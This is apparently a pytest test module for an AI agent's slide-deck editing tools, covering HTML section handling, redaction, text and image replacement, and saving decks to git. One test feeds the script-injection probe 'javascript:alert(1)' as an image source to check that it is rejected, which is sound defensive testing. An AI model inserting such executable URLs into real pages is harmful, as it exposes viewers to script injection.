"""Unit tests for slides tool helpers (no Forgejo)."""

from __future__ import annotations

import contextvars
import json
import sys
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest
from naas_abi_core.services.agent.context import (
    agent_container,
    agent_user_id,
    slides_active_slug,
    slides_active_title,
    slides_brief,
    slides_research_queries,
    slides_research_required,
)
from naas_abi_core.services.source_control.adapters.secondary.InMemoryAdapter import (
    InMemoryAdapter,
)
from naas_abi_core.services.source_control.SourceControlPorts import RepoNotFoundError
from naas_abi_core.services.source_control.SourceControlService import (
    SourceControlService,
)

from naas_abi.apps.nexus.apps.api.app.services.iam.names import workspace_container
from naas_abi.apps.nexus.apps.api.app.services.iam.testing import NexusIam
from naas_abi.tools.slides_tools import (
    _DATA_URL_RE,
    _READ_SECTION_BUDGET,
    _REDACTED_PLACEHOLDER,
    _WIPED_DECK_ERROR,
    _apply_replacements,
    _apply_replacements_in_section,
    _apply_section_writes,
    _cover_h1_text,
    _cover_subtitle_text,
    _deck_path,
    _delete_slide_html,
    _download_remote_image,
    _duplicate_slide_html,
    _ensure_coding_repo,
    _extract_profile_portrait_candidates,
    _forget_active_slugs,
    _friendly_sc_error,
    _image_dimensions,
    _image_query_for_slide,
    _insert_slide_html,
    _join_sections,
    _parse_section_writes,
    _persist_deck,
    _redact_data_urls,
    _reorder_slides_html,
    _replace_image_src_in_section,
    _replace_string_pairs,
    _replaceable_image_matches,
    _resolve_person_portrait,
    _resolve_slug,
    _restore_redacted_data_urls,
    _search_remote_images,
    _section_meta,
    _split_sections,
    _validate_section_edit,
    _view_for_llm,
    slides_tools,
)

_SAMPLE = """<!DOCTYPE html>
<html><head></head><body>
<main class="deck">
<section id="slide-cover" class="slide cover">
  <h1>Presentation Title &amp; Overview</h1>
  <img src="data:image/png;base64,AAAA" />
</section>
<!-- gap -->
<section id="slide-agenda" class="slide">
  <h1>Agenda</h1>
  <p>Session details</p>
</section>
</main>
<script>const IMG = {"hero": "data:image/png;base64,HEAVYASSETDATA"}</script>
</body></html>
"""


@pytest.fixture(autouse=True)
def _iam_allows(request, monkeypatch):
    """IAM allows every tool here, unless a test decides with it (``iam`` is a
    real IAM, ``authz_calls`` records what the tools ask)."""
    if {"iam", "authz_calls"} & set(request.fixturenames):
        return
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._authorize", lambda action, slug="-": None
    )
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools.readable_project_slugs",
        lambda kind, slugs: set(slugs),
    )


_TEMPLATE = (
    Path(__file__).resolve().parents[1]
    / "apps"
    / "nexus"
    / "assets"
    / "slides"
    / "templates"
    / "minimal-light-v1.html"
)


def test_redact_data_urls_shrinks_payload_and_counts():
    html = "x" + ("data:image/jpeg;base64," + ("A" * 5000)) + "y"
    redacted, count = _redact_data_urls(html)
    assert count == 1
    assert _REDACTED_PLACEHOLDER in redacted
    assert len(redacted) < len(html)


def _fetched(url: str, content_type: str, body: bytes):
    from naas_abi_core.utils.outbound import FetchedResponse

    return FetchedResponse(
        url=url,
        status_code=200,
        headers={"content-type": content_type},
        content=body,
        truncated=False,
    )


def test_download_remote_image_rejects_html_returned_with_http_200(monkeypatch):
    monkeypatch.setattr(
        "naas_abi_core.utils.outbound.fetch",
        lambda *_args, **_kwargs: _fetched(
            "https://images.example/photo", "text/html", b"<html>blocked</html>"
        ),
    )
    result = _download_remote_image("https://images.example/photo")
    assert "error" in result
    assert "supported" in result["error"]


def test_download_remote_image_returns_stable_local_asset_name(monkeypatch):
    payload = b"\x89PNG\r\n\x1a\nvalid-png"
    monkeypatch.setattr(
        "naas_abi_core.utils.outbound.fetch",
        lambda *_args, **_kwargs: _fetched(
            "https://images.example/photo.png", "image/png", payload
        ),
    )
    result = _download_remote_image("https://images.example/photo.png")
    assert result["bytes"] == payload
    assert result["media_type"] == "image/png"
    assert result["filename"].startswith("ai-")
    assert result["filename"].endswith(".png")


def test_image_dimensions_reads_png_header():
    payload = (
        b"\x89PNG\r\n\x1a\n"
        + b"\x00\x00\x00\rIHDR"
        + (1600).to_bytes(4, "big")
        + (900).to_bytes(4, "big")
    )
    assert _image_dimensions(payload, "image/png") == (1600, 900)


def test_search_remote_images_ignores_thumbnail_only_results(monkeypatch):
    class FakeDDGS:
        def images(self, _query, **_kwargs):
            return [
                {"thumbnail": "https://images.example/low.jpg"},
                {
                    "image": "https://images.example/original.jpg",
                    "title": "Original photo",
                },
            ]

    monkeypatch.setitem(sys.modules, "ddgs", SimpleNamespace(DDGS=FakeDDGS))
    result = _search_remote_images("electric mobility")
    assert result == [
        {
            "image_url": "https://images.example/original.jpg",
            "title": "Original photo",
            "source_url": "",
            "width": "",
            "height": "",
        }
    ]


def test_extract_profile_portrait_candidates_prefers_og_image():
    html = """
    <html><head>
      <meta property="og:image" content="/media/alex-morgan.jpg">
      <meta name="twitter:image" content="/media/social-card.jpg">
    </head><body>
      <img alt="Alex Morgan portrait" src="/media/portrait-thumb.jpg">
    </body></html>
    """
    candidates = _extract_profile_portrait_candidates(
        html,
        "https://profiles.example/people/alex-morgan",
        "Alex Morgan",
    )
    assert candidates
    assert (
        candidates[0]["image_url"] == "https://profiles.example/media/alex-morgan.jpg"
    )
    assert candidates[0]["source"] == "og:image"


def test_resolve_person_portrait_extracts_public_profile_image(monkeypatch):
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._fetch_public_profile_page",
        lambda url: {
            "final_url": url,
            "html": '<meta property="og:image" content="/people/alex-morgan.jpg">',
        },
    )
    result = _resolve_person_portrait(
        "Alex Morgan", "https://profiles.example/people/alex-morgan"
    )
    assert result["image_url"] == "https://profiles.example/people/alex-morgan.jpg"
    assert result["source"] == "og:image"


def test_resolve_person_portrait_does_not_guess_when_person_is_unknown():
    result = _resolve_person_portrait("Unknown Person")
    assert "error" in result
    assert "profile URL" in result["error"]


def test_split_sections_preserves_prefix_suffix_and_ids():
    prefix, sections, suffix = _split_sections(_SAMPLE)
    assert "<main" in prefix
    assert len(sections) == 2
    assert 'id="slide-cover"' in sections[0]
    assert 'id="slide-agenda"' in sections[1]
    assert "HEAVYASSETDATA" in suffix
    assert prefix + "".join(sections) + suffix == _SAMPLE


def test_section_meta_exposes_title_without_assets():
    _prefix, sections, _suffix = _split_sections(_SAMPLE)
    meta = _section_meta(0, sections[0])
    assert meta["index"] == 0
    assert meta["id"] == "slide-cover"
    assert "Presentation" in meta["title"]
    assert meta["redacted_assets"] == 1


def test_restore_redacted_data_urls_round_trip():
    original = (
        '<section><img src="data:image/png;base64,QQQQ"/>'
        '<img src="data:image/png;base64,RRRR"/></section>'
    )
    redacted, count = _redact_data_urls(original)
    assert count == 2
    edited = redacted.replace("<section>", '<section data-x="1">')
    restored = _restore_redacted_data_urls(edited, original)
    assert _DATA_URL_RE.findall(restored) == _DATA_URL_RE.findall(original)
    assert _REDACTED_PLACEHOLDER not in restored


def test_view_for_llm_strips_heavy_scripts():
    view = _view_for_llm(_SAMPLE)
    assert "html" not in view
    dumped = json.dumps(view)
    assert "HEAVYASSETDATA" not in dumped
    assert "data:image" not in dumped
    assert view["redacted_scripts"] >= 1
    assert view["chars_redacted"] < view["chars"]
    assert view["section_count"] == 2
    assert [row["title"] for row in view["sections"]] == [
        "Presentation Title &amp; Overview",
        "Agenda",
    ]


def test_resolve_slug_defaults_to_open_deck_context():
    token = slides_active_slug.set("q3-br")
    try:
        assert _resolve_slug("") == "q3-br"
        assert _resolve_slug("other-deck") == "other-deck"
    finally:
        slides_active_slug.reset(token)


def test_resolve_slug_errors_without_context():
    token = slides_active_slug.set(None)
    try:
        err = _resolve_slug("")
        assert isinstance(err, dict)
        assert "error" in err
    finally:
        slides_active_slug.reset(token)


def test_real_template_sections_round_trip_and_compact_view():
    if not _TEMPLATE.is_file():
        return
    html = _TEMPLATE.read_text()
    prefix, sections, suffix = _split_sections(html)
    assert len(sections) == 10
    assert prefix + "".join(sections) + suffix == html
    assert "Presentation Title" in sections[0]
    low = html.lower()
    assert "iso 27001" not in low
    view = _view_for_llm(html)
    # Editable surface must stay far below the ~256k-token failure mode.
    assert "html" not in view
    assert view["chars_redacted"] < 120_000
    assert view["section_count"] == 10
    assert len(view["sections"]) == 10


def test_apply_replacements_in_section_not_found_returns_target():
    # A failed scoped replace should hand back the (redacted) HTML of the
    # targeted section so the model can self-correct without a re-read.
    updated = _apply_replacements_in_section(
        _SAMPLE, "NO SUCH TEXT", "x", 0, section_index=0
    )
    # The low-level helper returns the plain not-found error; the tool layer is
    # what attaches the target section HTML (covered by the end-to-end test).
    assert isinstance(updated, dict)
    assert updated["error"] == "old string not found in deck"


def test_apply_replacements_rejects_html_in_plain_text_new_value():
    applied = _apply_replacements(_SAMPLE, "Session details", "<p>New copy</p>", 0)
    assert isinstance(applied, dict)
    assert "plain visible text" in applied["error"]

    escaped = _apply_replacements(
        _SAMPLE, "Session details", "&lt;p&gt;New copy&lt;/p&gt;", 0
    )
    assert isinstance(escaped, dict)
    assert "plain visible text" in escaped["error"]


def test_validate_section_edit_rejects_nested_paragraph_in_heading():
    original = '<section id="s1"><h1 data-element-id="title">Old</h1></section>'
    updated = '<section id="s1"><h1 data-element-id="title"><p>New</p></h1></section>'
    error = _validate_section_edit(original, updated)
    assert error is not None
    assert "nest <p>" in error


def test_validate_section_edit_rejects_visible_escaped_markup():
    original = '<section id="s1"><div data-element-id="body" data-semantic-role="text-body"><p>Old</p></div></section>'
    updated = '<section id="s1"><div data-element-id="body" data-semantic-role="text-body"><p>&lt;p style="color:red"&gt;New&lt;/p&gt;</p></div></section>'
    error = _validate_section_edit(original, updated)
    assert error is not None
    assert "visible HTML markup" in error


def test_validate_section_edit_allows_paragraph_after_heading():
    original = (
        '<section id="s1"><h1 data-element-id="title">Old</h1><p>Body</p></section>'
    )
    updated = (
        '<section id="s1"><h1 data-element-id="title">New</h1><p>Body</p></section>'
    )
    assert _validate_section_edit(original, updated) is None


def test_validate_section_edit_preserves_semantic_handles():
    original = (
        '<section id="s1"><h1 data-element-id="title" '
        'data-semantic-role="title">Old</h1></section>'
    )
    updated = '<section id="s1"><h1>New</h1></section>'
    error = _validate_section_edit(original, updated)
    assert error is not None
    assert "data-element-id" in error


def test_validate_section_edit_rejects_new_placeholder():
    original = '<section id="s1"><h1 data-element-id="title">Old</h1></section>'
    updated = '<section id="s1"><h1 data-element-id="title">Name</h1></section>'
    error = _validate_section_edit(original, updated)
    assert error is not None
    assert "placeholder" in error


def test_replace_image_src_preserves_layout_and_semantic_attributes():
    section = (
        '<section id="s1"><img data-element-id="photo-1" '
        'data-semantic-role="image" data-asset-name="old-photo" '
        'src="assets/old.jpg" style="position:absolute;left:12px;top:24px;'
        'width:400px;height:200px;object-fit:cover" alt="Old photo"></section>'
    )
    applied = _replace_image_src_in_section(
        section, "assets/new-photo.jpg", element_id="photo-1"
    )
    assert not isinstance(applied, dict)
    updated, old_src = applied
    assert old_src == "assets/old.jpg"
    assert 'src="assets/new-photo.jpg"' in updated
    assert (
        'style="position:absolute;left:12px;top:24px;width:400px;height:200px;object-fit:cover"'
        in updated
    )
    assert 'data-element-id="photo-1"' in updated
    assert 'data-asset-name="old-photo"' in updated


def test_replace_image_src_rejects_unsafe_or_ambiguous_targets():
    section = '<section><img data-asset-name="photo" src="assets/old.jpg"></section>'
    unsafe = _replace_image_src_in_section(
        section, "javascript:alert(1)", asset_name="photo"
    )
    assert isinstance(unsafe, dict)
    assert "executable" in unsafe["error"]
    missing = _replace_image_src_in_section(
        section + '<img data-asset-name="other" src="assets/other.jpg">',
        "assets/new.jpg",
        target="photo",
    )
    assert isinstance(missing, dict)
    assert "ambiguous" in missing["error"]


def test_replace_image_src_can_choose_main_photo_without_internal_location():
    section = (
        '<section><img data-semantic-role="brand-logo" src="assets/logo.svg" '
        'style="width:100px;height:40px">'
        '<img data-semantic-role="image" data-asset-role="hero-photo" '
        'src="assets/hero.jpg" style="width:800px;height:400px;object-fit:cover">'
        "</section>"
    )
    applied = _replace_image_src_in_section(
        section, "assets/new-hero.jpg", target="main photo"
    )
    assert not isinstance(applied, dict)
    updated, old_src = applied
    assert old_src == "assets/hero.jpg"
    assert 'src="assets/new-hero.jpg"' in updated
    assert 'src="assets/logo.svg"' in updated


def test_replaceable_image_matches_excludes_logos_icons_and_decorative_images():
    section = """
    <section id="s1">
      <img data-semantic-role="brand-logo" src="assets/logo.svg">
      <img class="icon" src="assets/icon.svg">
      <img data-semantic-role="decorative" src="assets/shape.png">
      <img data-semantic-role="image" data-asset-role="hero-photo"
           alt="vehicle assembly" src="assets/old.jpg">
    </section>
    """
    matches = _replaceable_image_matches(section)
    assert len(matches) == 1
    assert "vehicle assembly" in matches[0][1]


def test_image_query_for_slide_combines_theme_title_and_image_metadata():
    section = '<section><h1>Electric mobility</h1><img alt="battery plant" src="old.jpg"></section>'
    tag = _replaceable_image_matches(section)[0][1]
    query = _image_query_for_slide("automotive mobility", 2, section, tag)
    assert query == "automotive mobility Electric mobility battery plant"


def test_adapt_deck_images_replaces_editorial_images_and_preserves_logo(monkeypatch):
    sc = _bind_in_memory_git(monkeypatch)
    html = """<!DOCTYPE html><html><body><main>
    <section id="slide-one" class="slide"><h1>Electric mobility</h1>
      <img data-semantic-role="brand-logo" src="assets/logo.svg">
      <img data-semantic-role="image" alt="battery plant" src="assets/old-one.jpg"
           style="position:absolute;left:10px;top:20px;width:400px;height:200px;object-fit:cover">
    </section>
    <section id="slide-two" class="slide"><h1>Smart mobility</h1>
      <img data-semantic-role="image" alt="vehicle sensor" src="assets/old-two.jpg"
           style="position:absolute;left:30px;top:40px;width:300px;height:180px;object-fit:cover">
    </section>
    </main></body></html>"""
    _seed_in_memory_deck(sc, html)
    tokens = _slides_context()
    search_calls = []

    def fake_search(query, _max_results):
        search_calls.append(query)
        number = len(search_calls)
        return [
            {
                "image_url": f"https://images.example/low-{number}.png",
                "title": "Low quality",
            },
            {
                "image_url": f"https://images.example/high-{number}.png",
                "title": query,
            },
        ]

    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._search_remote_images", fake_search
    )
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._download_remote_image",
        lambda url: {
            "bytes": b"\x89PNG\r\n\x1a\nvalid",
            "filename": f"ai-{url.rsplit('/', 1)[-1]}",
            "media_type": "image/png",
            "final_url": url,
            "width": 500 if "/low-" in url else 1600,
            "height": 300 if "/low-" in url else 900,
        },
    )
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._persist_image_asset",
        lambda _slug, filename, _payload, _message: {
            "asset_path": f"assets/{filename}"
        },
    )
    try:
        adapt = next(
            tool for tool in slides_tools() if tool.name == "adapt_deck_images"
        )
        result = adapt.invoke({"theme": "automotive mobility"})
        assert result["images_found"] == 2
        assert result["images_replaced"] == 2
        assert len(result["queries"]) == 2
        assert all("automotive mobility" in query for query in search_calls)
        deck = sc.get_file(
            repo_id="abi/monorepo",
            path="slides/ws-test/untitled-local/deck.html",
            ref="slides/ws-test/untitled-local",
        )
        saved = deck.text or ""
        assert 'src="assets/logo.svg"' in saved
        assert 'src="assets/ai-high-1.png"' in saved
        assert 'src="assets/ai-high-2.png"' in saved
        assert 'src="assets/ai-low-1.png"' not in saved
        assert 'src="assets/ai-low-2.png"' not in saved
        assert (
            'style="position:absolute;left:10px;top:20px;width:400px;height:200px;object-fit:cover"'
            in saved
        )
    finally:
        _reset_tokens(tokens)


def test_replace_in_slides_deck_not_found_includes_target_section_html(monkeypatch):
    # A missed scoped replace hands back the (redacted) HTML of the targeted
    # section so the model can self-correct without a re-read round-trip.
    sc = _bind_in_memory_git(monkeypatch)
    sc.ensure_repo(owner="abi", name="monorepo")
    sc.create_branch(
        repo_id="abi/monorepo", name="slides/ws-test/untitled-local", from_ref="main"
    )
    sc.upsert_file(
        repo_id="abi/monorepo",
        path="slides/ws-test/untitled-local/deck.html",
        content=_SAMPLE,
        message="Seed deck",
        branch="slides/ws-test/untitled-local",
    )
    tokens = _slides_context()
    try:
        replace = next(t for t in slides_tools() if t.name == "replace_in_slides_deck")
        res = replace.invoke(
            {"old": "NO SUCH TEXT", "new": "x", "section_index": 0, "occurrence": 0}
        )
        assert res["error"] == "old string not found in deck"
        assert res["target_section_index"] == 0
        assert "<h1>" in res["target_section_html"]
        assert _REDACTED_PLACEHOLDER in res["target_section_html"]  # image redacted
    finally:
        _reset_tokens(tokens)
        slides_tools._read_section_calls = 0


def test_read_slides_section_budget_stops_runaway_reads(monkeypatch):
    # Repeated section reads must eventually be refused so the agent cannot
    # loop and bloat the model context until the call times out.
    sc = _bind_in_memory_git(monkeypatch)
    sc.ensure_repo(owner="abi", name="monorepo")
    sc.create_branch(
        repo_id="abi/monorepo", name="slides/ws-test/untitled-local", from_ref="main"
    )
    sc.upsert_file(
        repo_id="abi/monorepo",
        path="slides/ws-test/untitled-local/deck.html",
        content=_SAMPLE,
        message="Seed deck",
        branch="slides/ws-test/untitled-local",
    )
    tokens = _slides_context()
    try:
        read = next(t for t in slides_tools() if t.name == "read_slides_section")
        results = [
            read.invoke({"index": i % 2}) for i in range(_READ_SECTION_BUDGET + 2)
        ]
        # first budget-many succeed, the rest are refused
        assert all("html" in r for r in results[:_READ_SECTION_BUDGET])
        assert all("error" in r for r in results[_READ_SECTION_BUDGET:])
    finally:
        _reset_tokens(tokens)
        slides_tools._read_section_calls = 0


def test_replace_string_pairs_covers_amp_entity():
    pairs = _replace_string_pairs(
        "Presentation Title & Overview",
        "Presentation Title & Overview test",
    )
    olds = {o for o, _ in pairs}
    news = {n for _, n in pairs}
    assert "Presentation Title & Overview" in olds
    assert "Presentation Title &amp; Overview" in olds
    assert "Presentation Title &amp; Overview test" in news


def test_apply_replacements_updates_h1_and_script_footer():
    """Cover-like HTML: same title as both ``&amp;`` (H1) and ``&`` (script)."""
    html = (
        "<!DOCTYPE html><html><body><main>"
        '<section id="slide-cover" class="slide cover">'
        "<h1>Presentation Title &amp; Overview</h1>"
        "</section>"
        "</main>"
        '<script>const FOOTER_TXT = "Presentation Title & Overview";</script>'
        "</body></html>"
    )
    applied = _apply_replacements(
        html,
        "Presentation Title & Overview",
        "Presentation Title & Overview test",
        0,
    )
    assert not isinstance(applied, dict)
    updated, found, replaced = applied
    assert found == 2
    assert replaced == 2
    assert "<h1>Presentation Title &amp; Overview test</h1>" in updated
    assert 'FOOTER_TXT = "Presentation Title & Overview test"' in updated
    assert "Presentation Title &amp; Overview</h1>" not in updated
    assert _cover_h1_text(updated) == "Presentation Title & Overview test"


def test_section_scoped_replace_updates_cover_h1_not_document_title():
    """occurrence=1 document-wide hits <title>; section_index=0 hits cover H1."""
    html = (
        "<!DOCTYPE html><html><head>"
        "<title>Presentation Title &amp; Overview | Deck</title>"
        "</head><body><main>"
        '<section id="slide-cover">'
        "<h1>Presentation Title &amp; Overview</h1>"
        "</section>"
        '<section id="slide-two"><h1>Agenda</h1></section>'
        "</main>"
        '<script>const FOOTER_TXT = "Presentation Title & Overview";</script>'
        "</body></html>"
    )
    doc_first = _apply_replacements(
        html,
        "Presentation Title & Overview",
        "Presentation Title & Overview COCO",
        1,
    )
    assert not isinstance(doc_first, dict)
    updated_doc, found, replaced = doc_first
    assert found >= 3
    assert replaced == 1
    # Document-order first hit is <title>, not the visible cover H1.
    assert "<title>Presentation Title &amp; Overview COCO | Deck</title>" in updated_doc
    assert _cover_h1_text(updated_doc) == "Presentation Title & Overview"

    scoped = _apply_replacements_in_section(
        html,
        "Presentation Title & Overview",
        "Presentation Title & Overview COCO",
        0,
        section_index=0,
    )
    assert not isinstance(scoped, dict)
    updated, found, replaced, section_idx = scoped
    assert section_idx == 0
    assert found == 1
    assert replaced == 1
    assert _cover_h1_text(updated) == "Presentation Title & Overview COCO"
    assert "<title>Presentation Title &amp; Overview | Deck</title>" in updated


def test_apply_replacements_matches_mdash_entity_in_cover_subtitle():
    """Regression: searching unicode em dash must update ``&mdash;`` in Preview."""
    html = (
        "<!DOCTYPE html><html><body><main>"
        '<section id="slide-cover" class="slide cover">'
        "<h1>Presentation Title</h1>"
        '<p class="subtitle">Securing quality certification &mdash; best practices '
        "and a phased delivery roadmap.</p>"
        "</section>"
        "</main>"
        '<script>const NOTE = "certification — best practices";</script>'
        "</body></html>"
    )
    assert _cover_subtitle_text(html)
    assert "—" in _cover_subtitle_text(html)  # unescaped view
    # Search with entity form (what Abi often copies from read tools).
    applied = _apply_replacements(
        html,
        "certification &mdash; best practices",
        "certification: best practices",
        0,
    )
    assert not isinstance(applied, dict)
    updated, found, replaced = applied
    assert found >= 2  # subtitle entity + script unicode
    assert replaced == found
    assert "&mdash;" not in updated
    assert "—" not in updated.split("<script>")[0]
    assert "certification: best practices" in updated
    assert "certification: best practices" in (_cover_subtitle_text(updated) or "")

    # Search with literal unicode em dash must also hit ``&mdash;``.
    applied2 = _apply_replacements(
        html,
        "certification — best practices",
        "certification: best practices",
        0,
    )
    assert not isinstance(applied2, dict)
    updated2, found2, _replaced2 = applied2
    assert found2 >= 2
    assert "certification: best practices" in (_cover_subtitle_text(updated2) or "")


def test_apply_replacements_real_template_cover_title():
    if not _TEMPLATE.is_file():
        return
    html = _TEMPLATE.read_text()
    before = _cover_h1_text(html)
    assert before == "Presentation Title"
    applied = _apply_replacements(
        html,
        "Presentation Title",
        "Presentation Title test",
        0,
    )
    assert not isinstance(applied, dict)
    updated, found, replaced = applied
    assert found >= 2
    assert replaced == found
    assert "<h1>Presentation Title test</h1>" in updated
    assert _cover_h1_text(updated) == "Presentation Title test"


def _bind_in_memory_git(monkeypatch):
    sc = SourceControlService(InMemoryAdapter())
    monkeypatch.setattr("naas_abi.tools.slides_tools._get_source_control", lambda: sc)
    monkeypatch.setattr("naas_abi.tools.slides_tools._repo_id", lambda: "abi/monorepo")
    return sc


def _seed_in_memory_deck(sc, html: str, *, slug: str = "untitled-local"):
    sc.ensure_repo(owner="abi", name="monorepo")
    branch = f"slides/ws-test/{slug}"
    names = {b.name for b in sc.list_branches(repo_id="abi/monorepo")}
    if branch not in names:
        default = "main" if "main" in names else next(iter(names))
        sc.create_branch(repo_id="abi/monorepo", name=branch, from_ref=default)
    sc.upsert_file(
        repo_id="abi/monorepo",
        path=f"slides/ws-test/{slug}/deck.html",
        content=html,
        message="Seed deck",
        branch=branch,
    )
    return sc


def _slides_context(*, workspace: str = "ws-test", slug: str = "untitled-local"):
    _forget_active_slugs()
    tokens = [
        agent_container.set(workspace_container(None, workspace)),
        slides_active_slug.set(slug),
        agent_user_id.set("user-1"),
        slides_research_required.set(False),
        slides_research_queries.set(None),
    ]
    return tokens


def _reset_tokens(tokens) -> None:
    agent_container.reset(tokens[0])
    slides_active_slug.reset(tokens[1])
    agent_user_id.reset(tokens[2])
    slides_research_required.reset(tokens[3])
    slides_research_queries.reset(tokens[4])


def test_friendly_sc_error_never_returns_raw_repo_id():
    assert _friendly_sc_error(RepoNotFoundError("abi/monorepo")) == _WIPED_DECK_ERROR
    assert (
        _friendly_sc_error(
            RepoNotFoundError("abi/monorepo:slides/ws-test/untitled-local/deck.html")
        )
        == _WIPED_DECK_ERROR
    )
    assert (
        _friendly_sc_error(
            RepoNotFoundError("abi/monorepo@slides/ws-test/untitled-local")
        )
        == _WIPED_DECK_ERROR
    )
    assert _friendly_sc_error(RepoNotFoundError("abi/monorepo")) != "abi/monorepo"


def test_ensure_coding_repo_seeds_empty_in_memory_on_write(monkeypatch):
    sc = _bind_in_memory_git(monkeypatch)
    try:
        sc.list_branches(repo_id="abi/monorepo")
        raise AssertionError("empty in_memory should not have the coding repo")
    except RepoNotFoundError as exc:
        assert str(exc) == "abi/monorepo"
    tokens = _slides_context()
    try:
        assert _ensure_coding_repo() == "abi/monorepo"
        assert [b.name for b in sc.list_branches(repo_id="abi/monorepo")]
        result = _persist_deck(
            "untitled-local",
            "<html><body><main><section class='slide'>"
            "<h1>Iran now</h1></section></main></body></html>",
            "Write via Abi",
        )
        assert result.get("error") != "abi/monorepo"
        assert "error" not in result, result
        assert result["path"] == "slides/ws-test/untitled-local/deck.html"
        assert result["branch"] == "slides/ws-test/untitled-local"
        deck = sc.get_file(
            repo_id="abi/monorepo",
            path="slides/ws-test/untitled-local/deck.html",
            ref="slides/ws-test/untitled-local",
        )
        assert "Iran now" in (deck.text or "")
        meta = sc.get_file(
            repo_id="abi/monorepo",
            path="slides/ws-test/untitled-local/project.json",
            ref="slides/ws-test/untitled-local",
        )
        assert "ws-test" in (meta.text or "")
    finally:
        _reset_tokens(tokens)


def test_persist_deck_uses_tool_default_type_for_unprefixed_message(monkeypatch):
    """A free-text agent message with no type(scope): prefix must bucket into
    the calling tool's own Conventional Commits type (e.g. "fix" for a text
    replace), not the non-bumping "chore" fallback — otherwise the deck
    version never advances even though real content changed."""
    _bind_in_memory_git(monkeypatch)
    tokens = _slides_context()
    try:
        _ensure_coding_repo()
        result = _persist_deck(
            "untitled-local",
            "<html><body><main><section class='slide'>"
            "<h1>Updated date</h1></section></main></body></html>",
            "Update the conference date on the cover slide",
            default_type="fix",
        )
        assert "error" not in result, result
        assert result["message"].startswith("fix(slides): ")
        assert "Update the conference date" in result["message"]
    finally:
        _reset_tokens(tokens)


def test_replace_write_path_matches_ui_create(monkeypatch):
    """UI create seeds namespaced deck.html; replace must edit that file."""
    sc = _bind_in_memory_git(monkeypatch)
    sc.ensure_repo(owner="abi", name="monorepo")
    sc.create_branch(
        repo_id="abi/monorepo",
        name="slides/ws-test/untitled-local",
        from_ref="main",
    )
    seed = (
        "<!DOCTYPE html><html><body><main>"
        '<section id="slide-cover" class="slide cover">'
        "<h1>Presentation Title</h1>"
        "</section></main></body></html>"
    )
    sc.upsert_file(
        repo_id="abi/monorepo",
        path="slides/ws-test/untitled-local/deck.html",
        content=seed,
        message="Seed deck",
        branch="slides/ws-test/untitled-local",
    )
    sc.upsert_file(
        repo_id="abi/monorepo",
        path="slides/ws-test/untitled-local/project.json",
        content='{"slug":"untitled-local","workspace_id":"ws-test"}\n',
        message="Seed project",
        branch="slides/ws-test/untitled-local",
    )
    tokens = _slides_context()
    try:
        assert _deck_path("untitled-local") == "slides/ws-test/untitled-local/deck.html"
        replace = next(t for t in slides_tools() if t.name == "replace_in_slides_deck")
        result = replace.invoke(
            {
                "old": "Presentation Title",
                "new": "Iran briefing",
                "section_index": 0,
                "occurrence": 0,
            }
        )
        assert result.get("error") != "abi/monorepo"
        assert "error" not in result, result
        assert result["path"] == "slides/ws-test/untitled-local/deck.html"
        assert result.get("cover_h1_updated") is True
        deck = sc.get_file(
            repo_id="abi/monorepo",
            path="slides/ws-test/untitled-local/deck.html",
            ref="slides/ws-test/untitled-local",
        )
        assert _cover_h1_text(deck.text or "") == "Iran briefing"
    finally:
        _reset_tokens(tokens)


def test_missing_repo_error_is_wipe_message(monkeypatch):
    class _MissingRepo:
        def ensure_repo(self, **_kwargs):
            raise RepoNotFoundError("abi/monorepo")

        def list_branches(self, **_kwargs):
            raise RepoNotFoundError("abi/monorepo")

        def upsert_file(self, **_kwargs):
            raise RepoNotFoundError("abi/monorepo")

    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._get_source_control",
        lambda: _MissingRepo(),
    )
    monkeypatch.setattr("naas_abi.tools.slides_tools._repo_id", lambda: "abi/monorepo")
    tokens = _slides_context()
    try:
        result = _persist_deck(
            "untitled-local",
            "<html><body><main><section><h1>X</h1></section></main></body></html>",
            "Write via Abi",
        )
        assert result.get("error") == _WIPED_DECK_ERROR
        assert result.get("error") != "abi/monorepo"
    finally:
        _reset_tokens(tokens)


def _main_chat_context(*, workspace: str = "ws-test"):
    """Main chat surface: authenticated, but no deck open."""
    _forget_active_slugs()
    return [
        agent_container.set(workspace_container(None, workspace)),
        slides_active_slug.set(None),
        agent_user_id.set("user-1"),
        slides_research_required.set(False),
        slides_research_queries.set(None),
    ]


def test_create_slides_project_from_main_chat_without_an_open_deck(monkeypatch):
    """Capability A: Abi can create a deck from the ordinary chat surface."""
    sc = _bind_in_memory_git(monkeypatch)
    tokens = _main_chat_context()
    try:
        create = next(t for t in slides_tools() if t.name == "create_slides_project")
        result = create.invoke({"title": "Latest News About AI"})
        assert "error" not in result, result
        slug = result["slug"]
        assert slug == "latest-news-about-ai"
        assert result["branch"] == "slides/ws-test/latest-news-about-ai"
        assert result["path"] == "slides/ws-test/latest-news-about-ai/deck.html"
        assert result["title"] == "Latest News About AI"

        deck = sc.get_file(
            repo_id="abi/monorepo",
            path=result["path"],
            ref=result["branch"],
        )
        assert deck.text and "<section" in deck.text.lower()
        project = sc.get_file(
            repo_id="abi/monorepo",
            path="slides/ws-test/latest-news-about-ai/project.json",
            ref=result["branch"],
        )
        assert '"workspace_id": "ws-test"' in (project.text or "")

        # The new deck becomes the active one, so a later tool call in the
        # same turn resolves to it without being passed a slug. Asserted
        # through the tool boundary because LangChain runs each tool in an
        # isolated context, where a ContextVar set by create is not visible.
        sections = next(t for t in slides_tools() if t.name == "list_slides_sections")
        listed = sections.invoke({})
        assert "error" not in listed, listed
        assert listed["slug"] == slug
    finally:
        _reset_tokens(tokens)


def test_create_slides_project_avoids_colliding_with_an_existing_slug(monkeypatch):
    sc = _bind_in_memory_git(monkeypatch)
    tokens = _main_chat_context()
    try:
        create = next(t for t in slides_tools() if t.name == "create_slides_project")
        first = create.invoke({"title": "AI News"})
        second = create.invoke({"title": "AI News"})
        assert first["slug"] != second["slug"]
        assert second["slug"].startswith("ai-news")
        names = {b.name for b in sc.list_branches(repo_id="abi/monorepo")}
        assert first["branch"] in names
        assert second["branch"] in names
    finally:
        _reset_tokens(tokens)


_FRENCH_BRIEF = "fais des slides sur les matériaux de construction"


def test_create_slides_project_names_the_deck_after_a_french_brief(monkeypatch):
    """The model often passes the raw request. Name the deck after the topic."""
